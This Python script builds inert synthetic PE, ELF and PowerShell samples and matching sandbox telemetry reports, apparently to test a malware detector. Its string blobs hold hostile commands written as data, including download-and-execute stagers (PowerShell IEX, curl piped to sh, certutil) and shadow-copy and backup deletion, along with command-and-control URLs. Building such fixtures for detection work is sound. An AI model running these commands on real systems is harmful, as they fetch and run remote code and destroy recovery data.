"""Generate inert synthetic PE, ELF, and script test fixtures plus matching sandbox telemetry.

All generated binaries are strictly non-functional test structures containing
inert stub bytes and documentation-range (RFC 5737) network indicators.
"""

from __future__ import annotations

import base64
import hashlib
import json
import random
import struct
from pathlib import Path


def _align(val: int, alignment: int) -> int:
    return (val + alignment - 1) // alignment * alignment


def build_synthetic_pe(
    imports: dict[str, list[str]],
    strings_blob: bytes,
    *,
    is_64bit: bool = True,
    rwx_text: bool = False,
    high_entropy_payload: bool = False,
    with_tls: bool = False,
    pdb_path: bytes | None = None,
    compile_timestamp: int = 0x67000000,
    seed: int = 1337,
) -> bytes:
    """Construct a valid minimal PE32 or PE32+ binary with real import tables."""
    file_align = 0x200
    sec_align = 0x1000
    header_size = 0x400

    # Section 1: .text (inert NOPs or deterministic high-entropy bytes)
    if high_entropy_payload:
        rng = random.Random(seed)
        text_raw = bytes(rng.randrange(0, 256) for _ in range(2048))
    else:
        text_raw = (b"\x90" * 512) + b"\xc3" + (b"\x00" * 511)
    text_padded = text_raw.ljust(_align(len(text_raw), file_align), b"\x00")

    # Section 2: .rdata (strings + optional Debug Dir + real Import Directory)
    rdata_rva = 0x2000
    buf = bytearray()
    buf.extend(strings_blob)
    if not buf.endswith(b"\x00"):
        buf.append(0)
    while len(buf) % 16 != 0:
        buf.append(0)

    # Optional TLS directory (24 bytes on PE32, 40 bytes on PE32+)
    tls_rva = 0
    tls_size = 0
    if with_tls:
        tls_rva = rdata_rva + len(buf)
        image_base = 0x140000000 if is_64bit else 0x400000
        cb_va = image_base + rdata_rva + len(buf) + 64
        if is_64bit:
            buf.extend(struct.pack("<QQQQII", 0, 0, 0, cb_va, 0, 0))
            tls_size = 40
        else:
            buf.extend(struct.pack("<IIIIII", 0, 0, 0, cb_va, 0, 0))
            tls_size = 24
        while len(buf) % 16 != 0:
            buf.append(0)

    # Optional CodeView RSDS Debug entry
    debug_rva = 0
    debug_size = 0
    if pdb_path:
        cv_offset = len(buf)
        cv_data = b"RSDS" + (b"\x11" * 16) + struct.pack("<I", 1) + pdb_path + b"\x00"
        buf.extend(cv_data)
        while len(buf) % 4 != 0:
            buf.append(0)
        debug_rva = rdata_rva + len(buf)
        debug_size = 28
        buf.extend(
            struct.pack(
                "<IIHHIIII",
                0,
                compile_timestamp,
                0,
                0,
                2,  # IMAGE_DEBUG_TYPE_CODEVIEW
                len(cv_data),
                rdata_rva + cv_offset,
                header_size + len(text_padded) + cv_offset,
            )
        )
        while len(buf) % 16 != 0:
            buf.append(0)

    # Build Import Directory Table inside .rdata
    import_rva = 0
    import_size = 0
    if imports:
        ptr_fmt = "<Q" if is_64bit else "<I"
        ptr_size = 8 if is_64bit else 4
        dll_items = list(imports.items())
        n_dlls = len(dll_items)

        # Layout: [Descriptors (n+1)*20] [ILT pointers] [IAT pointers] [DLL names + Hint/Name entries]
        desc_start = len(buf)
        desc_table_size = (n_dlls + 1) * 20
        total_funcs = sum(len(fns) for _, fns in dll_items)
        ilt_start = desc_start + desc_table_size
        ilt_size = (total_funcs + n_dlls) * ptr_size
        iat_start = ilt_start + ilt_size
        names_start = iat_start + ilt_size

        buf.extend(b"\x00" * (desc_table_size + 2 * ilt_size))

        # Write DLL names and Hint/Name entries, collecting RVAs
        dll_name_rvas: list[int] = []
        func_rvas: list[list[int]] = []
        for dll_name, fn_list in dll_items:
            dll_name_rvas.append(rdata_rva + len(buf))
            buf.extend(dll_name.encode("ascii") + b"\x00")
            if len(buf) % 2:
                buf.append(0)
            fn_rva_list = []
            for fn in fn_list:
                fn_rva_list.append(rdata_rva + len(buf))
                buf.extend(struct.pack("<H", 0) + fn.encode("ascii") + b"\x00")
                if len(buf) % 2:
                    buf.append(0)
            func_rvas.append(fn_rva_list)

        # Populate Descriptors, ILT, and IAT
        thunk_cursor = 0
        for idx, (_, _) in enumerate(dll_items):
            ilt_rva = rdata_rva + ilt_start + thunk_cursor * ptr_size
            iat_rva = rdata_rva + iat_start + thunk_cursor * ptr_size
            struct.pack_into(
                "<IIIII",
                buf,
                desc_start + idx * 20,
                ilt_rva,
                0,
                0,
                dll_name_rvas[idx],
                iat_rva,
            )
            for fn_rva in func_rvas[idx]:
                struct.pack_into(ptr_fmt, buf, ilt_start + thunk_cursor * ptr_size, fn_rva)
                struct.pack_into(ptr_fmt, buf, iat_start + thunk_cursor * ptr_size, fn_rva)
                thunk_cursor += 1
            thunk_cursor += 1  # null terminator thunk

        import_rva = rdata_rva + desc_start
        import_size = desc_table_size

    rdata_raw = bytes(buf)
    rdata_padded = rdata_raw.ljust(_align(len(rdata_raw), file_align), b"\x00")

    # Data Directories (16 entries * 8 bytes)
    dirs = [(0, 0)] * 16
    if import_rva:
        dirs[1] = (import_rva, import_size)
    if debug_rva:
        dirs[6] = (debug_rva, debug_size)
    if tls_rva:
        dirs[9] = (tls_rva, tls_size)
    dirs_bytes = b"".join(struct.pack("<II", rva, sz) for rva, sz in dirs)

    # Optional Header
    text_vsize = _align(len(text_raw), sec_align)
    rdata_vsize = _align(len(rdata_raw), sec_align)
    size_of_image = 0x1000 + text_vsize + rdata_vsize

    if is_64bit:
        machine = 0x8664
        opt_hdr = struct.pack(
            "<HBBIIIIIQIIHHHHHHIIIIHHQQQQII",
            0x020B,          # PE32+
            14, 0,           # Linker
            len(text_padded),
            len(rdata_padded),
            0,               # Uninitialized
            0x1000,          # EntryPoint
            0x1000,          # BaseOfCode
            0x140000000,     # ImageBase
            sec_align,
            file_align,
            6, 0, 0, 0, 6, 0, 0,
            size_of_image,
            header_size,
            0,               # CheckSum
            3,               # WINDOWS_CUI
            0x8160,          # HIGH_ENTROPY_VA | DYNAMIC_BASE | NX_COMPAT | TERMINAL_SERVER_AWARE
            0x100000, 0x1000,
            0x100000, 0x1000,
            0,
            16,
        ) + dirs_bytes
    else:
        machine = 0x014C
        opt_hdr = struct.pack(
            "<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
            0x010B,          # PE32
            14, 0,
            len(text_padded),
            len(rdata_padded),
            0,
            0x1000,
            0x1000,
            0x2000,
            0x400000,
            sec_align,
            file_align,
            6, 0, 0, 0, 6, 0, 0,
            size_of_image,
            header_size,
            0,
            3,
            0x0140,          # DYNAMIC_BASE | NX_COMPAT
            0x100000, 0x1000,
            0x100000, 0x1000,
            0,
            16,
        ) + dirs_bytes

    coff_hdr = struct.pack(
        "<HHIIIHH",
        machine,
        2,  # NumberOfSections
        compile_timestamp,
        0,
        0,
        len(opt_hdr),
        0x0022 if is_64bit else 0x0102,
    )

    text_chars = 0xE0000020 if rwx_text else 0x60000020
    sec_text = struct.pack(
        "<8sIIIIIIHHI",
        b".text\x00\x00\x00",
        len(text_raw),
        0x1000,
        len(text_padded),
        header_size,
        0, 0, 0, 0,
        text_chars,
    )
    sec_rdata = struct.pack(
        "<8sIIIIIIHHI",
        b".rdata\x00\x00",
        len(rdata_raw),
        rdata_rva,
        len(rdata_padded),
        header_size + len(text_padded),
        0, 0, 0, 0,
        0x40000040,  # CNT_INITIALIZED_DATA | MEM_READ
    )

    dos_hdr = bytearray(0x80)
    dos_hdr[0:2] = b"MZ"
    struct.pack_into("<I", dos_hdr, 0x3C, 0x80)

    headers = bytes(dos_hdr) + b"PE\x00\x00" + coff_hdr + opt_hdr + sec_text + sec_rdata
    headers = headers.ljust(header_size, b"\x00")
    return headers + text_padded + rdata_padded


def build_synthetic_elf64(
    needed_libs: list[str],
    imported_symbols: list[str],
    rodata_blob: bytes,
    *,
    executable_stack: bool = False,
    e_type: int = 3,  # ET_DYN
) -> bytes:
    """Construct a valid minimal ELF64 binary with PT_INTERP, PT_GNU_STACK, .dynsym, and .dynamic."""
    ehdr_size = 64
    phdr_size = 56
    n_phdrs = 4  # PT_LOAD, PT_INTERP, PT_DYNAMIC, PT_GNU_STACK
    phdrs_end = ehdr_size + n_phdrs * phdr_size

    interp_bytes = b"/lib64/ld-linux-x86-64.so.2\x00"
    interp_off = _align(phdrs_end, 16)

    text_off = _align(interp_off + len(interp_bytes), 16)
    text_bytes = b"\x90" * 128 + b"\xc3" + b"\x00" * 127

    rodata_off = _align(text_off + len(text_bytes), 16)
    rodata_bytes = rodata_blob + (b"\x00" if not rodata_blob.endswith(b"\x00") else b"")

    # .dynstr
    dynstr_buf = bytearray(b"\x00")
    lib_offsets = []
    for lib in needed_libs:
        lib_offsets.append(len(dynstr_buf))
        dynstr_buf.extend(lib.encode("ascii") + b"\x00")
    sym_offsets = []
    for sym in imported_symbols:
        sym_offsets.append(len(dynstr_buf))
        dynstr_buf.extend(sym.encode("ascii") + b"\x00")
    dynstr_off = _align(rodata_off + len(rodata_bytes), 16)
    dynstr_bytes = bytes(dynstr_buf)

    # .dynsym (Elf64_Sym = 24 bytes each, index 0 = null symbol)
    dynsym_buf = bytearray(24)
    for soff in sym_offsets:
        # st_name, st_info=(STB_GLOBAL<<4 | STT_FUNC)=0x12, st_other=0, st_shndx=0 (SHN_UNDEF), st_value=0, st_size=0
        dynsym_buf.extend(struct.pack("<IBBHQQ", soff, 0x12, 0, 0, 0, 0))
    dynsym_off = _align(dynstr_off + len(dynstr_bytes), 16)
    dynsym_bytes = bytes(dynsym_buf)

    # .dynamic (Elf64_Dyn = 16 bytes each)
    dyn_entries = []
    for loff in lib_offsets:
        dyn_entries.append((1, loff))  # DT_NEEDED
    dyn_entries.append((5, dynstr_off))   # DT_STRTAB
    dyn_entries.append((6, dynsym_off))   # DT_SYMTAB
    dyn_entries.append((10, len(dynstr_bytes)))  # DT_STRSZ
    dyn_entries.append((11, 24))          # DT_SYMENT
    dyn_entries.append((0, 0))            # DT_NULL
    dynamic_bytes = b"".join(struct.pack("<qQ", tag, val) for tag, val in dyn_entries)
    dynamic_off = _align(dynsym_off + len(dynsym_bytes), 16)

    # .shstrtab
    shstr_names = [b"", b".interp", b".text", b".rodata", b".dynstr", b".dynsym", b".dynamic", b".shstrtab"]
    shstr_buf = bytearray()
    sh_name_offs = []
    for nm in shstr_names:
        sh_name_offs.append(len(shstr_buf))
        shstr_buf.extend(nm + b"\x00")
    shstr_off = _align(dynamic_off + len(dynamic_bytes), 16)
    shstr_bytes = bytes(shstr_buf)

    shoff = _align(shstr_off + len(shstr_bytes), 16)
    total_file_size = shoff + 8 * 64
    image = bytearray(total_file_size)

    # Place payloads
    image[interp_off : interp_off + len(interp_bytes)] = interp_bytes
    image[text_off : text_off + len(text_bytes)] = text_bytes
    image[rodata_off : rodata_off + len(rodata_bytes)] = rodata_bytes
    image[dynstr_off : dynstr_off + len(dynstr_bytes)] = dynstr_bytes
    image[dynsym_off : dynsym_off + len(dynsym_bytes)] = dynsym_bytes
    image[dynamic_off : dynamic_off + len(dynamic_bytes)] = dynamic_bytes
    image[shstr_off : shstr_off + len(shstr_bytes)] = shstr_bytes

    # ELF64 Header
    e_ident = b"\x7fELF" + bytes([2, 1, 1, 0]) + (b"\x00" * 8)
    struct.pack_into(
        "<16sHHIQQQIHHHHHH",
        image,
        0,
        e_ident,
        e_type,
        62,            # EM_X86_64
        1,             # EV_CURRENT
        text_off,      # e_entry
        ehdr_size,     # e_phoff
        shoff,         # e_shoff
        0,             # e_flags
        ehdr_size,     # e_ehsize
        phdr_size,     # e_phentsize
        n_phdrs,       # e_phnum
        64,            # e_shentsize
        8,             # e_shnum
        7,             # e_shstrndx
    )

    # Program Headers: (p_type, p_flags, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_align)
    stack_flags = 7 if executable_stack else 6  # RWX vs RW
    phdrs = [
        (1, 5, 0, 0, 0, shoff, shoff, 0x1000),                           # PT_LOAD
        (3, 4, interp_off, interp_off, interp_off, len(interp_bytes), len(interp_bytes), 1),  # PT_INTERP
        (2, 6, dynamic_off, dynamic_off, dynamic_off, len(dynamic_bytes), len(dynamic_bytes), 8),  # PT_DYNAMIC
        (0x6474E551, stack_flags, 0, 0, 0, 0, 0, 16),                    # PT_GNU_STACK
    ]
    for i, ph in enumerate(phdrs):
        struct.pack_into("<IIQQQQQQ", image, ehdr_size + i * phdr_size, *ph)

    # Section Headers (8 sections * 64 bytes)
    # Indices: 0=NULL, 1=.interp, 2=.text, 3=.rodata, 4=.dynstr, 5=.dynsym, 6=.dynamic, 7=.shstrtab
    shdrs = [
        (sh_name_offs[0], 0, 0, 0, 0, 0, 0, 0, 0, 0),
        (sh_name_offs[1], 1, 2, interp_off, interp_off, len(interp_bytes), 0, 0, 1, 0),
        (sh_name_offs[2], 1, 6, text_off, text_off, len(text_bytes), 0, 0, 16, 0),
        (sh_name_offs[3], 1, 2, rodata_off, rodata_off, len(rodata_bytes), 0, 0, 16, 0),
        (sh_name_offs[4], 3, 2, dynstr_off, dynstr_off, len(dynstr_bytes), 0, 0, 1, 0),
        (sh_name_offs[5], 11, 2, dynsym_off, dynsym_off, len(dynsym_bytes), 4, 1, 8, 24),
        (sh_name_offs[6], 6, 3, dynamic_off, dynamic_off, len(dynamic_bytes), 4, 0, 8, 16),
        (sh_name_offs[7], 3, 0, 0, shstr_off, len(shstr_bytes), 0, 0, 1, 0),
    ]
    for i, sh in enumerate(shdrs):
        struct.pack_into("<IIQQQQIIQQ", image, shoff + i * 64, *sh)

    return bytes(image)


def main() -> None:
    root = Path(__file__).resolve().parent
    susp_dir = root / "suspicious"
    benign_dir = root / "benign"
    sandbox_dir = root.parent / "sandbox_data"
    susp_dir.mkdir(parents=True, exist_ok=True)
    benign_dir.mkdir(parents=True, exist_ok=True)
    sandbox_dir.mkdir(parents=True, exist_ok=True)

    # 1. Synthetic Suspicious PE Injector + C2 + XOR Backup URL + Base64 Command
    xor_backup = bytes(b ^ 0x55 for b in b"https://backup-c2-node.top/beacon\x00")
    ps_cmd = "powershell -NoP -W Hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.44:8080/stager.ps1')"
    ps_b64 = base64.b64encode(ps_cmd.encode("utf-16le")).decode("ascii")
    pe1_strings = (
        b"http://198.51.100.44:8080/gate.php\x00"
        b"https://cdn-telemetry-update.xyz/stage2.bin\x00"
        b"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SysHealth\x00"
        b"Global\\InjMutex_91A2\x00"
        b"\\\\.\\pipe\\telemetry_ipc\x00"
        + f"powershell -EncodedCommand {ps_b64}\x00".encode("ascii")
        + b"\x00"
        + xor_backup
    )
    pe1_bytes = build_synthetic_pe(
        imports={
            "kernel32.dll": [
                "VirtualAllocEx",
                "WriteProcessMemory",
                "CreateRemoteThread",
                "OpenProcess",
                "LoadLibraryA",
                "GetProcAddress",
            ],
            "advapi32.dll": ["RegSetValueExA", "RegCreateKeyExA"],
            "wininet.dll": ["InternetOpenA", "InternetOpenUrlA", "HttpSendRequestA"],
        },
        strings_blob=pe1_strings,
        is_64bit=True,
        rwx_text=True,
        high_entropy_payload=True,
        with_tls=True,
        pdb_path=rb"C:\build\agent\synthetic_injector.pdb",
        seed=42,
    )
    pe1_path = susp_dir / "suspicious_pe_injector.exe"
    pe1_path.write_bytes(pe1_bytes)

    # 2. Synthetic Suspicious PE Anti-VM + Ransomware Prep Fixture
    pe2_strings = (
        b"SbieDll.dll\x00VBoxService\x00VMware\x00"
        b"vssadmin.exe delete shadows /all /quiet\x00"
        b"wbadmin delete catalog -quiet\x00"
        b"bcdedit /set {default} recoveryenabled No\x00"
        b"YOUR FILES HAVE BEEN ENCRYPTED\x00"
        b"http://192.0.2.99/ransom_checkin\x00"
        b"bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq\x00"
        + "README_RESTORE.txt".encode("utf-16le")
        + b"\x00\x00"
    )
    pe2_bytes = build_synthetic_pe(
        imports={
            "kernel32.dll": [
                "CheckRemoteDebuggerPresent",
                "GetTickCount",
                "CreateProcessA",
            ],
            "ntdll.dll": ["NtQueryInformationProcess"],
            "advapi32.dll": ["CryptEncrypt", "CryptGenKey"],
        },
        strings_blob=pe2_strings,
        is_64bit=False,
        rwx_text=False,
        high_entropy_payload=False,
        with_tls=False,
        compile_timestamp=0,  # Zeroed timestamp anomaly
    )
    pe2_path = susp_dir / "suspicious_pe_ransom_evader.exe"
    pe2_path.write_bytes(pe2_bytes)

    # 3. Synthetic Suspicious ELF64 LD_PRELOAD Rootkit & Reverse Shell Fixture
    elf1_strings = (
        b"/etc/ld.so.preload\x00LD_PRELOAD\x00RTLD_NEXT\x00"
        b"PTRACE_TRACEME\x00/proc/self/status\x00TracerPid\x00"
        b"/bin/sh\x00/etc/cron.d/sys_sync\x00"
        b"http://203.0.113.77/bot.elf\x00"
        b"curl http://203.0.113.77/update.sh | sh\x00"
    )
    elf1_bytes = build_synthetic_elf64(
        needed_libs=["libc.so.6", "libdl.so.2"],
        imported_symbols=["dlsym", "readdir", "fopen", "ptrace", "socket", "connect", "dup2", "execve"],
        rodata_blob=elf1_strings,
        executable_stack=True,
        e_type=3,
    )
    elf1_path = susp_dir / "suspicious_elf_rootkit.elf"
    elf1_path.write_bytes(elf1_bytes)

    # 4. Synthetic Suspicious PowerShell Dropper Script
    ps_dropper_cmd = "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://drop-stage.xyz/module.ps1')"
    ps_dropper_b64 = base64.b64encode(ps_dropper_cmd.encode("utf-16le")).decode("ascii")
    ps1_content = (
        "# Synthetic inert PowerShell dropper test fixture\n"
        f"powershell.exe -WindowStyle Hidden -EncodedCommand {ps_dropper_b64}\n"
        "certutil -urlcache -split -f http://192.0.2.55/loader.bin C:\\Users\\Public\\loader.bin\n"
    )
    (susp_dir / "suspicious_ps_dropper.ps1").write_text(ps1_content, encoding="utf-8")

    # 5. Benign PE Control Fixture (includes MSVC CRT IsDebuggerPresent & XML schema URI!)
    benign_pe_bytes = build_synthetic_pe(
        imports={
            "kernel32.dll": [
                "IsDebuggerPresent",
                "QueryPerformanceCounter",
                "GetTickCount",
                "GetSystemTimeAsFileTime",
                "HeapAlloc",
                "HeapFree",
                "ExitProcess",
            ]
        },
        strings_blob=(
            b"Diagnostic Utility v2.4.1\x00"
            b"https://schemas.microsoft.com/2003/10/serialization/\x00"
            b"Usage: diag_tool.exe --check-disk\x00"
        ),
        is_64bit=True,
        rwx_text=False,
        high_entropy_payload=False,
        with_tls=False,
        compile_timestamp=0x67100000,
    )
    (benign_dir / "benign_pe_utility.exe").write_bytes(benign_pe_bytes)

    # 6. Benign ELF Control Fixture
    benign_elf_bytes = build_synthetic_elf64(
        needed_libs=["libc.so.6"],
        imported_symbols=["printf", "malloc", "free", "strlen", "exit"],
        rodata_blob=b"Inventory helper v1.0.0\x00All checks passed.\x00",
        executable_stack=False,
        e_type=3,
    )
    (benign_dir / "benign_elf_tool.elf").write_bytes(benign_elf_bytes)

    # 7. Benign Admin PowerShell Script
    benign_ps = (
        "# Benign system volume check script\n"
        "Get-Volume | Where-Object { $_.DriveLetter } | Select-Object DriveLetter, SizeRemaining | Format-Table\n"
        "Write-Output 'Disk inventory completed successfully.'\n"
    )
    (benign_dir / "benign_admin_script.ps1").write_text(benign_ps, encoding="utf-8")

    # Generate Matching Controlled Sandbox Telemetry JSON Reports
    pe1_sha = hashlib.sha256(pe1_bytes).hexdigest()
    pe2_sha = hashlib.sha256(pe2_bytes).hexdigest()
    elf1_sha = hashlib.sha256(elf1_bytes).hexdigest()

    sb_pe1 = {
        "sample_sha256": pe1_sha,
        "sample_name": "suspicious_pe_injector.exe",
        "sandbox_engine": "SyntheticControlSandbox v2.1",
        "execution_duration_sec": 62.5,
        "evasion_detected": False,
        "processes": [
            {"process_name": "suspicious_pe_injector.exe", "pid": 4120, "command_line": "suspicious_pe_injector.exe"},
            {"process_name": "svchost.exe", "pid": 4388, "command_line": "C:\\Windows\\System32\\svchost.exe"},
        ],
        "network": {
            "dns_queries": [{"query": "cdn-telemetry-update.xyz"}, {"query": "stage2-runtime-dga.net"}],
            "http_requests": [
                {"url": "http://198.51.100.44:8080/gate.php"},
                {"url": "https://cdn-telemetry-update.xyz/stage2.bin"},
                {"url": "http://stage2-runtime-dga.net/checkin"},
            ],
            "tcp_udp_connections": [{"dst_ip": "198.51.100.44", "dst_port": 8080}],
        },
        "filesystem": {
            "created": ["C:\\Users\\Public\\stage2.bin"],
            "dropped_files": [
                {
                    "name": "stage2.bin",
                    "path": "C:\\Users\\Public\\stage2.bin",
                    "sha256": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
                }
            ],
        },
        "registry": {
            "set_values": ["HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SysHealth"]
        },
        "mutexes": ["Global\\InjMutex_91A2", "\\\\.\\pipe\\telemetry_ipc"],
        "observed_capabilities": [
            "process_injection",
            "persistence",
            "network_c2",
            "execution_and_dynamic_loading",
        ],
        "behavioral_signatures": [
            {"name": "allocates_rwx_remote_memory", "severity": 3, "description": "Injected thread into svchost.exe"},
            {"name": "creates_run_key_persistence", "severity": 3, "description": "Added HKCU Run key SysHealth"},
        ],
    }
    (sandbox_dir / "suspicious_pe_injector.json").write_text(json.dumps(sb_pe1, indent=2), encoding="utf-8")

    # Cuckoo/CAPE format report showing anti-sandbox early exit!
    sb_pe2_cuckoo = {
        "info": {"package": "CAPE-Sandbox", "duration": 8.4},
        "target": {"file": {"name": "suspicious_pe_ransom_evader.exe", "sha256": pe2_sha}},
        "behavior": {
            "processes": [
                {"process_name": "suspicious_pe_ransom_evader.exe", "pid": 2048, "command_line": "suspicious_pe_ransom_evader.exe"}
            ],
            "summary": {
                "file_created": [],
                "regkey_written": [],
                "mutex": [],
            },
        },
        "network": {"dns": [], "http": [], "hosts": []},
        "dropped": [],
        "observed_capabilities": ["anti_debug_evasion"],
        "signatures": [
            {
                "name": "anti_sandbox_early_exit",
                "severity": 3,
                "description": "Probed SbieDll.dll and VBoxService then terminated cleanly before payload execution.",
            }
        ],
    }
    (sandbox_dir / "suspicious_pe_ransom_evader_cuckoo.json").write_text(
        json.dumps(sb_pe2_cuckoo, indent=2), encoding="utf-8"
    )

    sb_elf1 = {
        "sample_sha256": elf1_sha,
        "sample_name": "suspicious_elf_rootkit.elf",
        "sandbox_engine": "LinuxTraceSandbox v1.4",
        "execution_duration_sec": 30.0,
        "evasion_detected": False,
        "processes": [{"process_name": "suspicious_elf_rootkit.elf", "pid": 9112, "command_line": "./suspicious_elf_rootkit.elf"}],
        "network": {
            "dns_queries": [],
            "http_requests": [{"url": "http://203.0.113.77/bot.elf"}],
            "tcp_udp_connections": [{"dst_ip": "203.0.113.77", "dst_port": 80}],
        },
        "filesystem": {
            "created": ["/etc/ld.so.preload", "/etc/cron.d/sys_sync", "/dev/shm/.kworker_cache"],
            "dropped_files": [],
        },
        "registry": {"set_values": []},
        "mutexes": [],
        "observed_capabilities": ["rootkit_hooking", "network_c2", "anti_debug_evasion", "execution_and_dynamic_loading"],
        "behavioral_signatures": [
            {"name": "modifies_ld_so_preload", "severity": 4, "description": "Wrote preload library path to /etc/ld.so.preload"}
        ],
    }
    (sandbox_dir / "suspicious_elf_rootkit.json").write_text(json.dumps(sb_elf1, indent=2), encoding="utf-8")

    print("Generated synthetic fixtures and sandbox telemetry:")
    for p in sorted(list(susp_dir.glob("*")) + list(benign_dir.glob("*"))):
        print(f"  sample: {p.relative_to(root.parent)} ({p.stat().st_size} bytes)")
    for s in sorted(sandbox_dir.glob("*.json")):
        print(f"  sandbox: {s.relative_to(root.parent)}")


if __name__ == "__main__":
    main()
